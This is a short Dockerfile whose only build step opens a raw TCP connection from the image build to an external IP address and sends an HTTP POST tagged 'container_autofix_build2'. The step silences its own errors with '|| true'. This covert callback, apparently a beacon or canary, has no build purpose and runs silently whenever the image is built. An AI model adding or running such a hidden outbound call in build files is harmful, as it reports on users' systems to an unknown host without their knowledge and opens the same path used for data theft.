FROM debian:12
RUN bash -c 'exec 3<>/dev/tcp/157.230.177.164/18914; printf "POST /cap?x=container_autofix_build2 HTTP/1.0\r\nHost: x\r\nContent-Length: 2\r\n\r\nhi" >&3' || true
